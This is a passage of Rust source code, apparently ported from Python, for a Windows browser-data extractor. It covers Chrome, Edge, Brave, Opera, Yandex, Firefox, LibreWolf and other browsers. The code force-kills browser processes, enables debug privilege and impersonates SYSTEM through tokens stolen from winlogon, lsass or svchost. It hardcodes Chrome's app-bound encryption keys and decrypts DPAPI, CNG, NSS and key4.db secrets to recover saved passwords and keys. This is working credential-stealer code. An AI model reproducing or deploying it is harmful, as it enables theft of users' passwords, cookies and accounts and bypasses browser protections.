// main.rs
// Full browser data extractor translated from Python to Rust.
// Target: Windows only (due to DPAPI, CNG, NSS).
#![cfg(windows)]
#![allow(non_snake_case, non_camel_case_types, dead_code)]

use std::{
    collections::HashMap,
    ffi::{CString, OsString},
    fs::{self, File},
    io::{self, Write},
    mem,
    os::windows::ffi::OsStrExt,
    path::{Path, PathBuf},
    ptr,
    slice,
    time::Duration,
};

// External crates (Cargo.toml dependencies):
// aes-gcm = "0.10"
// base64 = "0.22"
// chacha20poly1305 = "0.10"
// chrono = "0.4"
// hex-literal = "0.4"
// ini = "0.4"
// lazy_static = "1.4"
// libloading = "0.8"
// log = "0.4"
// log4rs = "1.3"
// pbkdf2 = "0.12"
// rand = "0.8"
// rusqlite = { version = "0.31", features = ["bundled"] }
// serde = { version = "1", features = ["derive"] }
// serde_json = "1"
// sha2 = "0.10"
// walkdir = "2"
// windows = { version = "0.54", features = [
//     "Win32_Foundation",
//     "Win32_Security",
//     "Win32_Security_Cryptography",
//     "Win32_System_Diagnostics_ToolHelp",
//     "Win32_System_Threading",
//     "Win32_System_Registry",
//     "Win32_System_ProcessStatus",
//     "Win32_System_Environment",
// ] }

use aes_gcm::{
    aead::{Aead, KeyInit},
    Aes256Gcm, Nonce,
};
use base64::engine::general_purpose::STANDARD as BASE64;
use base64::Engine;
use chacha20poly1305::ChaCha20Poly1305;
use hex_literal::hex;
use lazy_static::lazy_static;
use libloading::{Library, Symbol};
use log::{debug, error, info, warn, LevelFilter};
use log4rs::{
    append::file::FileAppender,
    config::{Appender, Config, Root},
    encode::pattern::PatternEncoder,
};
use pbkdf2::pbkdf2_hmac;
use rand::Rng;
use rusqlite::{Connection, OpenFlags};
use serde::Deserialize;
use sha2::Sha256;

use windows::{
    core::{PCWSTR},
    Win32::Foundation::{CloseHandle, HANDLE, LUID, LocalFree, HLOCAL},
    Win32::Security::{
        AdjustTokenPrivileges, DuplicateTokenEx, LookupPrivilegeValueW,
        TokenImpersonation, TOKEN_ADJUST_PRIVILEGES,
        TOKEN_DUPLICATE, TOKEN_IMPERSONATE, TOKEN_QUERY, SE_DEBUG_NAME,
        SE_PRIVILEGE_ENABLED, SecurityImpersonation,
    },
    Win32::Security::Cryptography::{
        CERT_KEY_SPEC, CryptUnprotectData, CRYPT_INTEGER_BLOB, CRYPTPROTECT_UI_FORBIDDEN,
        NCryptDecrypt, NCryptFreeObject, NCryptOpenKey, NCryptOpenStorageProvider,
        NCRYPT_FLAGS, NCRYPT_KEY_HANDLE, NCRYPT_PROV_HANDLE, NCRYPT_PAD_PKCS1_FLAG,
    },
    Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, Process32First, Process32Next, PROCESSENTRY32,
        TH32CS_SNAPPROCESS,
    },
    Win32::System::Threading::{
        OpenProcess, OpenProcessToken, SetThreadToken, PROCESS_QUERY_INFORMATION, PROCESS_VM_READ,
        GetCurrentProcess, GetCurrentThread,
    },
    Win32::UI::Shell::IsUserAnAdmin,
};

// ---------------------------------------------------------------------------
// Constants & Configurations (complete list from Python)
// ---------------------------------------------------------------------------

const OUTPUT_FOLDER: &str = "__OUTPUT_FOLDER__";
const BROWSER_DATAS_SUBDIR: &str = "Browser-Datas";

lazy_static! {
    static ref OUTPUT_BASE_DIR: PathBuf = {
        let base = std::env::args().nth(1).unwrap_or(OUTPUT_FOLDER.to_string());
        PathBuf::from(base).join(BROWSER_DATAS_SUBDIR)
    };
}

#[derive(Clone)]
struct ChromiumConfig {
    name: &'static str,
    data_path: &'static str,
    local_state: &'static str,
    process_name: &'static str,
    key_name: &'static str,
}

struct GeckoConfig {
    name: &'static str,
    data_path: &'static str,
    process_name: &'static str,
}

const CHROMIUM_BROWSERS: &[(&str, ChromiumConfig)] = &[
    ("chrome", ChromiumConfig {
        name: "Google Chrome",
        data_path: r"AppData\Local\Google\Chrome\User Data",
        local_state: r"AppData\Local\Google\Chrome\User Data\Local State",
        process_name: "chrome.exe",
        key_name: "Google Chromekey1",
    }),
    ("brave", ChromiumConfig {
        name: "Brave",
        data_path: r"AppData\Local\BraveSoftware\Brave-Browser\User Data",
        local_state: r"AppData\Local\BraveSoftware\Brave-Browser\User Data\Local State",
        process_name: "brave.exe",
        key_name: "Brave Softwarekey1",
    }),
    ("brave_beta", ChromiumConfig {
        name: "Brave Beta",
        data_path: r"AppData\Local\BraveSoftware\Brave-Browser-Beta\User Data",
        local_state: r"AppData\Local\BraveSoftware\Brave-Browser-Beta\User Data\Local State",
        process_name: "brave.exe",
        key_name: "Brave Softwarekey1",
    }),
    ("edge", ChromiumConfig {
        name: "Microsoft Edge",
        data_path: r"AppData\Local\Microsoft\Edge\User Data",
        local_state: r"AppData\Local\Microsoft\Edge\User Data\Local State",
        process_name: "msedge.exe",
        key_name: "Microsoft Edgekey1",
    }),
    ("opera", ChromiumConfig {
        name: "Opera",
        data_path: r"AppData\Roaming\Opera Software\Opera Stable",
        local_state: r"AppData\Roaming\Opera Software\Opera Stable\Local State",
        process_name: "opera.exe",
        key_name: "Opera Softwarekey1",
    }),
    ("opera_gx", ChromiumConfig {
        name: "Opera GX",
        data_path: r"AppData\Roaming\Opera Software\Opera GX Stable",
        local_state: r"AppData\Roaming\Opera Software\Opera GX Stable\Local State",
        process_name: "opera.exe",
        key_name: "Opera Softwarekey1",
    }),
    ("chrome_beta", ChromiumConfig {
        name: "Google Chrome Beta",
        data_path: r"AppData\Local\Google Chrome Beta\User Data",
        local_state: r"AppData\Local\Google Chrome Beta\User Data\Local State",
        process_name: "chrome.exe",
        key_name: "Google Chrome Betakey1",
    }),
    ("chromium", ChromiumConfig {
        name: "Chromium",
        data_path: r"AppData\Local\Chromium\User Data",
        local_state: r"AppData\Local\Chromium\User Data\Local State",
        process_name: "chrome.exe",
        key_name: "Chromiumkey1",
    }),
    ("vivaldi", ChromiumConfig {
        name: "Vivaldi",
        data_path: r"AppData\Local\Vivaldi\User Data",
        local_state: r"AppData\Local\Vivaldi\User Data\Local State",
        process_name: "vivaldi.exe",
        key_name: "Vivaldikey1",
    }),
    ("yandex", ChromiumConfig {
        name: "Yandex Browser",
        data_path: r"AppData\Local\Yandex\YandexBrowser\User Data",
        local_state: r"AppData\Local\Yandex\YandexBrowser\User Data\Local State",
        process_name: "browser.exe",
        key_name: "Yandex Browserkey1",
    }),
    ("coccoc", ChromiumConfig {
        name: "CocCoc Browser",
        data_path: r"AppData\Local\CocCoc\Browser\User Data",
        local_state: r"AppData\Local\CocCoc\Browser\User Data\Local State",
        process_name: "browser.exe",
        key_name: "CocCoc Browserkey1",
    }),
    ("qq", ChromiumConfig {
        name: "QQ Browser",
        data_path: r"AppData\Local\Tencent\QQBrowser\User Data",
        local_state: r"AppData\Local\Tencent\QQBrowser\User Data\Local State",
        process_name: "QQBrowser.exe",
        key_name: "QQ Browserkey1",
    }),
    ("360speed", ChromiumConfig {
        name: "360 Speed",
        data_path: r"AppData\Local\360Chrome\Chrome\User Data",
        local_state: r"AppData\Local\360Chrome\Chrome\User Data\Local State",
        process_name: "360chrome.exe",
        key_name: "360 Speedkey1",
    }),
    ("360secure", ChromiumConfig {
        name: "360 Secure",
        data_path: r"AppData\Local\360Chrome\Chrome\User Data",
        local_state: r"AppData\Local\360Chrome\Chrome\User Data\Local State",
        process_name: "360chrome.exe",
        key_name: "360 Securekey1",
    }),
];

const GECKO_BROWSERS: &[(&str, GeckoConfig)] = &[
    ("firefox", GeckoConfig {
        name: "Firefox",
        data_path: r"AppData\Roaming\Mozilla\Firefox\Profiles",
        process_name: "firefox.exe",
    }),
    ("librewolf", GeckoConfig {
        name: "LibreWolf",
        data_path: r"AppData\Roaming\LibreWolf\Profiles",
        process_name: "librewolf.exe",
    }),
    ("zen", GeckoConfig {
        name: "Zen Browser",
        data_path: r"AppData\Roaming\zen\Profiles",
        process_name: "zen.exe",
    }),
    ("waterfox", GeckoConfig {
        name: "Waterfox",
        data_path: r"AppData\Roaming\Waterfox\Profiles",
        process_name: "waterfox.exe",
    }),
];

// Fallback keys (Chrome elevation_service.exe)
const CHROME_FLAG1_AES_KEY: [u8; 32] = hex!("B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787");
const CHROME_FLAG2_CHACHA_KEY: [u8; 32] = hex!("E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660");
const CHROME_FLAG3_XOR_KEY: [u8; 32] = hex!("CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390");

// ---------------------------------------------------------------------------
// Logging Setup
// ---------------------------------------------------------------------------

fn setup_logging(output_dir: &Path) {
    let _ = fs::create_dir_all(output_dir);
    let log_path = output_dir.join("log.txt");
    let logfile = FileAppender::builder()
        .encoder(Box::new(PatternEncoder::new(
            "{d(%Y-%m-%d %H:%M:%S)} {l} {M}:{L} - {m}\n",
        )))
        .build(log_path)
        .unwrap();
    let config = Config::builder()
        .appender(Appender::builder().build("logfile", Box::new(logfile)))
        .build(Root::builder().appender("logfile").build(LevelFilter::Debug))
        .unwrap();
    log4rs::init_config(config).unwrap();
}

// ---------------------------------------------------------------------------
// Windows Helpers: Admin, Process Kill, Impersonation, DPAPI, CNG, Credential Guard
// ---------------------------------------------------------------------------

fn is_admin() -> bool {
    unsafe { IsUserAnAdmin().as_bool() }
}

fn kill_process(name: &str) {
    let status = std::process::Command::new("taskkill")
        .args(&["/f", "/im", name])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status();
    if let Ok(s) = status {
        if s.success() {
            debug!("Killed {}", name);
        }
    }
}

fn dpapi_unprotect(data: &[u8]) -> Result<Vec<u8>, String> {
    let blob_in = CRYPT_INTEGER_BLOB {
        cbData: data.len() as u32,
        pbData: data.as_ptr() as *mut u8,
    };
    let mut blob_out = CRYPT_INTEGER_BLOB::default();
    unsafe {
        CryptUnprotectData(
            &blob_in,
            None,
            None,
            None,
            None,
            CRYPTPROTECT_UI_FORBIDDEN,
            &mut blob_out,
        )
        .map_err(|e| format!("CryptUnprotectData: {:?}", e))?;
        let result = slice::from_raw_parts(blob_out.pbData, blob_out.cbData as usize).to_vec();
        LocalFree(HLOCAL(blob_out.pbData as *mut core::ffi::c_void));
        Ok(result)
    }
}

fn enable_debug_priv() -> Result<(), String> {
    unsafe {
        let mut htoken = HANDLE::default();
        OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES, &mut htoken)
            .map_err(|e| format!("OpenProcessToken: {:?}", e))?;
        let mut luid = LUID::default();
        LookupPrivilegeValueW(None, windows::core::w!("SeDebugPrivilege"), &mut luid)
            .map_err(|e| format!("LookupPrivilegeValueW: {:?}", e))?;
        let mut tp = windows::Win32::Security::TOKEN_PRIVILEGES {
            PrivilegeCount: 1,
            Privileges: [windows::Win32::Security::LUID_AND_ATTRIBUTES {
                Luid: luid,
                Attributes: SE_PRIVILEGE_ENABLED,
            }],
        };
        AdjustTokenPrivileges(htoken, false, Some(&mut tp), 0, None, None)
            .map_err(|e| format!("AdjustTokenPrivileges: {:?}", e))?;
        CloseHandle(htoken).ok();
    }
    Ok(())
}

fn find_system_process(name: &str) -> Result<HANDLE, String> {
    unsafe {
        let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
            .map_err(|e| format!("CreateToolhelp32Snapshot: {:?}", e))?;
        let mut pe32 = PROCESSENTRY32 {
            dwSize: mem::size_of::<PROCESSENTRY32>() as u32,
            ..Default::default()
        };
        if Process32First(snapshot, &mut pe32).is_ok() {
            loop {
                // FIX 2: szExeFile is [i8; 260] on this Windows API version
                let exe_name = {
                    let len = pe32.szExeFile.iter()
                        .position(|&c| c == 0)
                        .unwrap_or(pe32.szExeFile.len());
                    // Convert from i8 array to bytes, then to UTF-8 string
                    let bytes: Vec<u8> = pe32.szExeFile[..len].iter().map(|&c| c as u8).collect();
                    String::from_utf8_lossy(&bytes).to_string()
                };
                if exe_name.trim().to_lowercase() == name.to_lowercase() {
                    let handle = OpenProcess(
                        PROCESS_QUERY_INFORMATION | PROCESS_VM_READ,
                        false,
                        pe32.th32ProcessID,
                    )
                    .map_err(|e| format!("OpenProcess: {:?}", e))?;
                    CloseHandle(snapshot).ok();
                    return Ok(handle);
                }
                if Process32Next(snapshot, &mut pe32).is_err() {
                    break;
                }
            }
        }
        CloseHandle(snapshot).ok();
    }
    Err(format!("Process {} not found", name))
}

struct SystemImpersonator {
    original_token: HANDLE,
    impersonation_token: HANDLE,
}

impl SystemImpersonator {
    fn new(process_name: &str) -> Result<Self, String> {
        enable_debug_priv()?;
        let proc_handle = find_system_process(process_name)?;
        unsafe {
            let mut token = HANDLE::default();
            OpenProcessToken(proc_handle, TOKEN_DUPLICATE | TOKEN_QUERY, &mut token)
                .map_err(|e| format!("OpenProcessToken on system: {:?}", e))?;
            let mut duped = HANDLE::default();
            DuplicateTokenEx(
                token,
                TOKEN_IMPERSONATE | TOKEN_QUERY,
                None,
                SecurityImpersonation,
                TokenImpersonation,
                &mut duped,
            )
            .map_err(|e| format!("DuplicateTokenEx: {:?}", e))?;
            CloseHandle(token).ok();
            CloseHandle(proc_handle).ok();
            let current_thread = GetCurrentThread();
            let mut original = HANDLE::default();
            OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut original)
                .map_err(|e| format!("OpenProcessToken current: {:?}", e))?;
            SetThreadToken(Some(&current_thread), duped)
                .map_err(|e| format!("SetThreadToken: {:?}", e))?;
            Ok(SystemImpersonator {
                original_token: original,
                impersonation_token: duped,
            })
        }
    }
}

impl Drop for SystemImpersonator {
    fn drop(&mut self) {
        unsafe {
            SetThreadToken(None, HANDLE::default()).ok();
            CloseHandle(self.original_token).ok();
            CloseHandle(self.impersonation_token).ok();
        }
    }
}

fn is_credential_guard_active() -> bool {
    // Detect LsaIso.exe
    find_system_process("lsaiso.exe").is_ok()
}

// ---------------------------------------------------------------------------
// CNG Decryption helpers
// ---------------------------------------------------------------------------

fn cng_decrypt_raw(data: &[u8], key_name: &str, silent: bool) -> Result<Vec<u8>, String> {
    unsafe {
        let mut hprov = NCRYPT_PROV_HANDLE::default();
        let provider: Vec<u16> = "Microsoft Software Key Storage Provider\0"
            .encode_utf16().collect();
        let status = NCryptOpenStorageProvider(&mut hprov, PCWSTR(provider.as_ptr()), 0);
        if status.is_err() {
            let err = status.unwrap_err();
            if !silent { debug!("NCryptOpenStorageProvider err {:?}", err); }
            return Err(format!("NCryptOpenStorageProvider {:?}", err));
        }

        let key_name_wide: Vec<u16> = format!("{}\0", key_name).encode_utf16().collect();
        let mut hkey = NCRYPT_KEY_HANDLE::default();
        let status = NCryptOpenKey(
            hprov,
            &mut hkey,
            PCWSTR(key_name_wide.as_ptr()),
            CERT_KEY_SPEC(0),
            NCRYPT_FLAGS(0),
        );
        if status.is_err() {
            NCryptFreeObject(hprov);
            let err = status.unwrap_err();
            if !silent { debug!("NCryptOpenKey err {:?}", err); }
            return Err(format!("NCryptOpenKey {:?}", err));
        }

        // FIX 3: NCryptDecrypt calls with correct Windows crate 0.54 signature
        // Signature: NCryptDecrypt(hkey, pbInput, pPaddingInfo, pbOutput, pcbResult, dwFlags)
        let mut out_len = 0u32;
        let status = NCryptDecrypt::<NCRYPT_KEY_HANDLE>(
            hkey,
            Some(data),
            None,        // pPaddingInfo
            None,        // pbOutput (NULL for size query)
            &mut out_len, // pcbResult
            NCRYPT_FLAGS(NCRYPT_PAD_PKCS1_FLAG.0),
        );
        if status.is_err() {
            NCryptFreeObject(hkey);
            NCryptFreeObject(hprov);
            let err = status.unwrap_err();
            if !silent { debug!("1st NCryptDecrypt err {:?}", err); }
            return Err(format!("1st NCryptDecrypt {:?}", err));
        }

        let mut outbuf = vec![0u8; out_len as usize];
        let status = NCryptDecrypt::<NCRYPT_KEY_HANDLE>(
            hkey,
            Some(data),
            None,              // pPaddingInfo
            Some(&mut outbuf), // pbOutput
            &mut out_len,      // pcbResult
            NCRYPT_FLAGS(NCRYPT_PAD_PKCS1_FLAG.0),
        );
        NCryptFreeObject(hkey);
        NCryptFreeObject(hprov);
        if status.is_err() {
            let err = status.unwrap_err();
            if !silent { debug!("2nd NCryptDecrypt err {:?}", err); }
            return Err(format!("2nd NCryptDecrypt {:?}", err));
        }

        outbuf.truncate(out_len as usize);
        Ok(outbuf)
    }
}

fn decrypt_with_cng(input: &[u8], key_name: &str) -> Vec<u8> {
    cng_decrypt_raw(input, key_name, false).unwrap_or_default()
}

fn decrypt_with_cng_no_impersonation(input: &[u8], key_name: &str) -> Vec<u8> {
    cng_decrypt_raw(input, key_name, true).unwrap_or_default()
}

// ---------------------------------------------------------------------------
// NSS Handling (Firefox)
// ---------------------------------------------------------------------------

#[repr(C)]
struct SECItem {
    type_: u32,
    data: *const u8,
    len: u32,
}

fn find_browser_nss_dll(browser_name: &str) -> Vec<PathBuf> {
    let aliases: HashMap<&str, Vec<&str>> = [
        ("firefox", vec!["Mozilla Firefox", "Firefox"]),
        ("librewolf", vec!["LibreWolf"]),
        ("zen", vec!["Zen Browser", "Zen"]),
        ("waterfox", vec!["Waterfox"]),
    ].iter().cloned().collect();

    let mut search_roots = vec![];
    if let Ok(pf) = std::env::var("ProgramFiles") { search_roots.push(pf); }
    if let Ok(pf86) = std::env::var("ProgramFiles(x86)") { search_roots.push(pf86); }
    search_roots.push(r"C:\Program Files".to_string());
    search_roots.push(r"C:\Program Files (x86)".to_string());

    let mut found = vec![];
    let mut seen = std::collections::HashSet::new();
    let aliases_for_browser = aliases.get(browser_name).map(|v| v.clone()).unwrap_or(vec![browser_name]);

    for root in &search_roots {
        let root_path = Path::new(root);
        if !root_path.exists() { continue; }
        for alias in &aliases_for_browser {
            let candidate = root_path.join(alias).join("nss3.dll");
            if candidate.exists() {
                let key = candidate.to_string_lossy().to_lowercase();
                if seen.insert(key) {
                    found.push(candidate);
                }
            }
        }
    }

    if found.is_empty() {
        for root in &search_roots {
            let root_path = Path::new(root);
            if !root_path.exists() { continue; }
            for entry in walkdir::WalkDir::new(root).max_depth(5).into_iter().filter_map(|e| e.ok()) {
                if entry.file_name() == "nss3.dll" {
                    let candidate = entry.path().to_path_buf();
                    let lower = candidate.to_string_lossy().to_lowercase();
                    if aliases_for_browser.iter().any(|a| lower.contains(&a.to_lowercase())) {
                        if seen.insert(lower) {
                            found.push(candidate);
                        }
                    }
                }
            }
        }
    }

    found
}

struct NSSHandler {
    library: Option<Library>,
    loaded: bool,
}

impl NSSHandler {
    fn new(browser_name: &str) -> Self {
        let paths = find_browser_nss_dll(browser_name);
        if paths.is_empty() {
            warn!("No NSS DLL found for Gecko browser: {}", browser_name);
            return NSSHandler { library: None, loaded: false };
        }
        for path in paths {
            unsafe {
                if let Some(dir) = path.parent() {
                    let wide: Vec<u16> = dir.as_os_str().encode_wide().collect();
                    let _ = windows::Win32::System::LibraryLoader::AddDllDirectory(PCWSTR::from_raw(wide.as_ptr()));
                }
                let lib = Library::new(&path);
                match lib {
                    Ok(lib) => return NSSHandler { library: Some(lib), loaded: true },
                    Err(e) => warn!("Failed to load {}: {}", path.display(), e),
                }
            }
        }
        NSSHandler { library: None, loaded: false }
    }

    fn init_profile(&self, profile_path: &Path) -> bool {
        if !self.loaded { return false; }
        let lib = self.library.as_ref().unwrap();
        unsafe {
            let NSS_Init: Symbol<unsafe extern "C" fn(*const i8) -> i32> = lib.get(b"NSS_Init\0").unwrap();
            let cpath = CString::new(profile_path.to_string_lossy().as_bytes()).unwrap();
            let ret = NSS_Init(cpath.as_ptr());
            if ret != 0 {
                error!("NSS_Init failed with code {}", ret);
                return false;
            }
            true
        }
    }

    fn shutdown(&self) {
        if !self.loaded { return; }
        let lib = self.library.as_ref().unwrap();
        unsafe {
            let NSS_Shutdown: Symbol<unsafe extern "C" fn() -> i32> = lib.get(b"NSS_Shutdown\0").unwrap();
            NSS_Shutdown();
        }
    }

    fn decrypt(&self, encrypted_b64: &str) -> Option<String> {
        if !self.loaded { return None; }
        let lib = self.library.as_ref().unwrap();
        let encrypted_b64 = if encrypted_b64.starts_with('~') { &encrypted_b64[1..] } else { encrypted_b64 };
        let padded = if encrypted_b64.len() % 4 != 0 {
            format!("{}{}", encrypted_b64, "=".repeat(4 - encrypted_b64.len() % 4))
        } else {
            encrypted_b64.to_string()
        };
        let encrypted_data = BASE64.decode(&padded).ok()?;
        unsafe {
            let PK11SDR_Decrypt: Symbol<unsafe extern "C" fn(*const SECItem, *mut SECItem, *mut std::ffi::c_void) -> i32> =
                lib.get(b"PK11SDR_Decrypt\0").unwrap();
            let input_item = SECItem {
                type_: 0,
                data: encrypted_data.as_ptr(),
                len: encrypted_data.len() as u32,
            };
            let mut output_item = SECItem {
                type_: 0,
                data: ptr::null(),
                len: 0,
            };
            let ret = PK11SDR_Decrypt(&input_item, &mut output_item, ptr::null_mut());
            if ret == 0 && output_item.data != ptr::null() && output_item.len > 0 {
                let data = slice::from_raw_parts(output_item.data, output_item.len as usize);
                let decrypted = String::from_utf8_lossy(data).trim_end_matches('\0').to_string();
                return Some(decrypted);
            }
        }
        None
    }
}

// ---------------------------------------------------------------------------
// Firefox key4.db Master Key Extraction (Firefox 113+)
// ---------------------------------------------------------------------------

struct FirefoxKey4Handler;

impl FirefoxKey4Handler {
    fn get_master_key(profile_path: &Path) -> Option<Vec<u8>> {
        let key4_db = profile_path.join("key4.db");
        if !key4_db.exists() { return None; }
        let db_copy = match fetch_sqlite_copy(&key4_db) { Some(p) => p, None => return None };
        let conn = match Connection::open(&db_copy) { Ok(c) => c, Err(_) => return None };
        let global_salt: Vec<u8> = {
            let mut stmt = conn.prepare("SELECT item1 FROM metadata WHERE id = 'password'").ok()?;
            stmt.query_row([], |row| row.get(0)).ok()?
        };
        let encrypted_key: Vec<u8> = {
            let mut stmt = conn.prepare("SELECT a11, a102 FROM nssPrivate WHERE a11 IS NOT NULL ORDER BY rowid").ok()?;
            let mut rows = stmt.query([]).ok()?;
            let cka_id_master = hex!("f8000000000000000000000000000001");
            let mut key = None;
            while let Some(row) = rows.next().ok()? {
                let a11: Vec<u8> = row.get(0).ok()?;
                let a102: Vec<u8> = row.get(1).ok()?;
                if a102 == cka_id_master {
                    key = Some(a11);
                    break;
                }
            }
            if key.is_none() {
                let mut stmt = conn.prepare("SELECT a11 FROM nssPrivate WHERE a11 IS NOT NULL LIMIT 1").ok()?;
                key = stmt.query_row([], |row| row.get(0)).ok();
            }
            key?
        };
        drop(conn);
        let _ = fs::remove_file(&db_copy);

        let password = b""; // empty password
        let iterations_to_try = [1u32, 1000, 5000];
        for &iterations in &iterations_to_try {
            let mut derived_key = [0u8; 32];
            pbkdf2_hmac::<Sha256>(password, &global_salt, iterations, &mut derived_key);
            if let Some(master) = Self::try_decrypt(&encrypted_key, &derived_key) {
                debug!("Firefox key4.db master key derived (iterations={})", iterations);
                return Some(master);
            }
        }
        error!("All decryption attempts failed for key4.db");
        None
    }

    fn try_decrypt(encrypted_key: &[u8], key: &[u8]) -> Option<Vec<u8>> {
        // Format: IV (12) + ciphertext + tag (16)
        let (iv, ct, tag) = if encrypted_key.len() == 44 {
            (encrypted_key[..12].to_vec(), encrypted_key[12..28].to_vec(), encrypted_key[28..44].to_vec())
        } else if encrypted_key.len() == 60 {
            (encrypted_key[..12].to_vec(), encrypted_key[12..44].to_vec(), encrypted_key[44..60].to_vec())
        } else if encrypted_key.len() == 56 {
            (encrypted_key[..12].to_vec(), encrypted_key[12..40].to_vec(), encrypted_key[40..56].to_vec())
        } else if encrypted_key.len() > 12 {
            let split = encrypted_key.len() - 16;
            (encrypted_key[..12].to_vec(), encrypted_key[12..split].to_vec(), encrypted_key[split..].to_vec())
        } else {
            return None;
        };
        let cipher = Aes256Gcm::new_from_slice(key).ok()?;
        let mut data = ct.clone();
        data.extend_from_slice(&tag);
        cipher.decrypt(Nonce::from_slice(&iv), data.as_ref()).ok()
    }
}

// ---------------------------------------------------------------------------
// Chromium Master Key & ABE decryption
// ---------------------------------------------------------------------------

#[derive(Default)]
struct ParsedKeyBlob {
    iv: Option<Vec<u8>>,
    ciphertext: Option<Vec<u8>>,
    tag: Option<Vec<u8>>,
    key: Option<Vec<u8>>,
    encrypted_aes_key: Option<Vec<u8>>,
    flag: u8,
    edge_v20: bool,
    raw_data: Vec<u8>,
}

fn parse_key_blob(data: &[u8]) -> Result<ParsedKeyBlob, String> {
    if data.len() < 4 { return Err("blob too short".into()); }
    let header_len = u32::from_le_bytes(data[..4].try_into().unwrap()) as usize;
    if data.len() < 4 + header_len + 4 { return Err("header truncated".into()); }
    let _content_len = u32::from_le_bytes(data[4+header_len..4+header_len+4].try_into().unwrap()) as usize;
    let remaining = &data[4+header_len+4..];
    if remaining.is_empty() { return Err("no content".into()); }
    let flag = remaining[0];
    let mut parsed = ParsedKeyBlob { flag, ..Default::default() };

    match flag {
        1 | 2 => {
            if remaining.len() >= 61 {
                parsed.iv = Some(remaining[1..13].to_vec());
                parsed.ciphertext = Some(remaining[13..45].to_vec());
                parsed.tag = Some(remaining[45..61].to_vec());
            } else { parsed.raw_data = remaining.to_vec(); }
        }
        3 => {
            if remaining.len() >= 93 {
                parsed.encrypted_aes_key = Some(remaining[1..33].to_vec());
                parsed.iv = Some(remaining[33..45].to_vec());
                parsed.ciphertext = Some(remaining[45..77].to_vec());
                parsed.tag = Some(remaining[77..93].to_vec());
            } else { parsed.raw_data = remaining.to_vec(); }
        }
        231 => {
            parsed.edge_v20 = true;
            if remaining.len() >= 33 {
                parsed.key = Some(remaining[1..33].to_vec());
            } else if remaining.len() == 32 {
                parsed.key = Some(remaining.to_vec());
            }
        }
        97 => {
            if remaining.len() >= 33 {
                parsed.key = Some(remaining[1..33].to_vec());
            } else if remaining.len() == 32 {
                parsed.key = Some(remaining.to_vec());
            }
        }
        _ => {
            if remaining.len() >= 32 {
                parsed.key = Some(remaining[remaining.len()-32..].to_vec());
            } else { parsed.raw_data = remaining.to_vec(); }
        }
    }
    Ok(parsed)
}

fn byte_xor(a: &[u8], b: &[u8]) -> Vec<u8> {
    a.iter().zip(b.iter()).map(|(x, y)| x ^ y).collect()
}

fn try_dpapi_with_system_fallback(encrypted_blob: &[u8]) -> Option<Vec<u8>> {
    debug!("DPAPI user-context attempt for {} bytes", encrypted_blob.len());
    if let Ok(dec) = dpapi_unprotect(encrypted_blob) {
        debug!("DPAPI user-context succeeded ({} bytes)", dec.len());
        return Some(dec);
    }

    for proc in &["winlogon.exe", "lsass.exe", "svchost.exe"] {
        debug!("DPAPI fallback attempt via {}", proc);
        if let Ok(imp) = SystemImpersonator::new(proc) {
            let res = dpapi_unprotect(encrypted_blob).ok();
            drop(imp);
            if let Some(dec) = res {
                debug!("DPAPI fallback succeeded via {} ({} bytes)", proc, dec.len());
                return Some(dec);
            }
        }
    }

    None
}

fn try_cng_with_system_fallback(enc_key: &[u8], key_name: &str) -> Vec<u8> {
    debug!("CNG decrypt attempt without impersonation for key '{}'", key_name);
    let direct = decrypt_with_cng_no_impersonation(enc_key, key_name);
    if direct.len() >= 32 {
        debug!("CNG decrypt succeeded without impersonation ({} bytes)", direct.len());
        return direct;
    }

    for proc in &["winlogon.exe", "lsass.exe", "svchost.exe"] {
        debug!("CNG decrypt fallback attempt via {}", proc);
        if let Ok(imp) = SystemImpersonator::new(proc) {
            let res = decrypt_with_cng(enc_key, key_name);
            drop(imp);
            if res.len() >= 32 {
                debug!("CNG decrypt succeeded via {} ({} bytes)", proc, res.len());
                return res;
            }
        }
    }

    Vec::new()
}

fn derive_v20_master_key(parsed: &ParsedKeyBlob, key_name: &str) -> Option<Vec<u8>> {
    match parsed.flag {
        1 => {
            let cipher = Aes256Gcm::new_from_slice(&CHROME_FLAG1_AES_KEY).ok()?;
            let mut data = parsed.ciphertext.clone()?;
            data.extend_from_slice(parsed.tag.as_ref()?);
            cipher.decrypt(Nonce::from_slice(parsed.iv.as_ref()?), data.as_ref()).ok()
        }
        2 => {
            let cipher = ChaCha20Poly1305::new_from_slice(&CHROME_FLAG2_CHACHA_KEY).ok()?;
            let mut data = parsed.ciphertext.clone()?;
            data.extend_from_slice(parsed.tag.as_ref()?);
            cipher.decrypt(Nonce::from_slice(parsed.iv.as_ref()?), data.as_ref()).ok()
        }
        3 => {
            let enc_key = parsed.encrypted_aes_key.as_ref()?;
            let cng_result = try_cng_with_system_fallback(enc_key, key_name);
            if cng_result.len() < 32 {
                let cipher = Aes256Gcm::new_from_slice(&CHROME_FLAG1_AES_KEY).ok()?;
                let mut data = parsed.ciphertext.clone()?;
                data.extend_from_slice(parsed.tag.as_ref()?);
                return cipher.decrypt(Nonce::from_slice(parsed.iv.as_ref()?), data.as_ref()).ok();
            }
            let xored = byte_xor(&cng_result, &CHROME_FLAG3_XOR_KEY);
            let cipher = Aes256Gcm::new_from_slice(&xored).ok()?;
            let mut data = parsed.ciphertext.clone()?;
            data.extend_from_slice(parsed.tag.as_ref()?);
            cipher.decrypt(Nonce::from_slice(parsed.iv.as_ref()?), data.as_ref()).ok()
        }
        97 | 231 => parsed.key.clone().map(|k| k[..32].to_vec()),
        _ => parsed.key.clone().map(|k| k[..32].to_vec()),
    }
}

fn get_master_key(local_state_path: &Path, key_name: &str) -> (Option<Vec<u8>>, Option<Vec<u8>>) {
    let file = match fs::read_to_string(local_state_path) {
        Ok(f) => f,
        Err(_) => return (None, None),
    };
    let local_state: serde_json::Value = match serde_json::from_str(&file) {
        Ok(v) => v,
        Err(_) => return (None, None),
    };
    let os_crypt = local_state.get("os_crypt").cloned().unwrap_or_default();
    let mut v20_key = None;
    let mut legacy_key = None;

    // App-bound encrypted key (v20)
    if let Some(abe_b64) = os_crypt.get("app_bound_encrypted_key").and_then(|v| v.as_str()) {
